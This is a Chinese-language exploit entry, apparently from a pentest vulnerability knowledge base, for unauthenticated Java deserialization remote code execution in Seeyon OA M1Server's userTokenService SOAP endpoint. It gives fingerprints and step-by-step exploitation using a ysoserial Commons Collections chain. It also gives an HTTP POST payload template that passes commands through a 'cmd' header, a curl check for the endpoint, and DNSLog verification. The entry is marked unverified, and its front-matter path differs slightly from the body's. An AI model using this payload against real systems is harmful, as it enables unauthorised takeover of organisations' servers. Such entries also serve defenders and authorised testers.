---
title: 致远OA M1Server userTokenService 反序列化 RCE
severity: critical
product: seeyon-oa
versions: M1
ports: 80, 8080
keywords: SEEYON-M1SERVER-DESER-RCE, rce, deserialization, 无需认证, 国产, oa, 致远, Seeyon, esn_mobile_pns, userTokenService, seeyon-oa
entry: 确认目标存在 /esnmobilepns/service/userTokenService SOAP 接口
verified: false
sources: WgpSec AboutSecurity · Vuln/web/seeyon-oa/SEEYON-M1SERVER-DESER-RCE.md
---

## 指纹

- 致远
- Seeyon
- esn_mobile_pns
- userTokenService

## 漏洞描述

致远OA M1Server 的 userTokenService SOAP 接口存在 Java 反序列化漏洞，攻击者可利用 Commons Collections 利用链实现未授权 RCE。

## 影响版本

- 致远 M1

## 前置条件

- 无需认证，可直接利用
- 目标需部署 M1Server 移动端服务（esn_mobile_pns）

## 利用步骤

1. 确认目标存在 `/esn_mobile_pns/service/userTokenService` SOAP 接口
2. 使用 ysoserial 生成 Commons Collections 反序列化利用链
3. 通过 SOAP 请求的 `addToken` 方法发送恶意序列化数据
4. 通过 `cmd` header 传入命令，实现远程代码执行

## Payload

```http
POST /esn_mobile_pns/service/userTokenService HTTP/1.1
Host: target
Content-Type: text/xml
cmd: id

<soapenv:Envelope xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:ser="http://service.pns.mobile.esn.seeyon.com/">
<soapenv:Header/>
<soapenv:Body>
<ser:addToken>
<arg0>
<aced_commons_collections_payload_here>
</arg0>
</ser:addToken>
</soapenv:Body>
</soapenv:Envelope>
```

使用 ysoserial 生成 Commons Collections 利用链，命令通过 `cmd` header 传入。

## 验证方法

响应中包含命令执行结果，或通过 DNSLog 回连确认。

## 指纹确认

```bash
curl -s -o /dev/null -w "%{http_code}" "http://target/esn_mobile_pns/service/userTokenService"
```

## 参考

- 上游条目：WgpSec AboutSecurity `Vuln/web/seeyon-oa/SEEYON-M1SERVER-DESER-RCE.md`
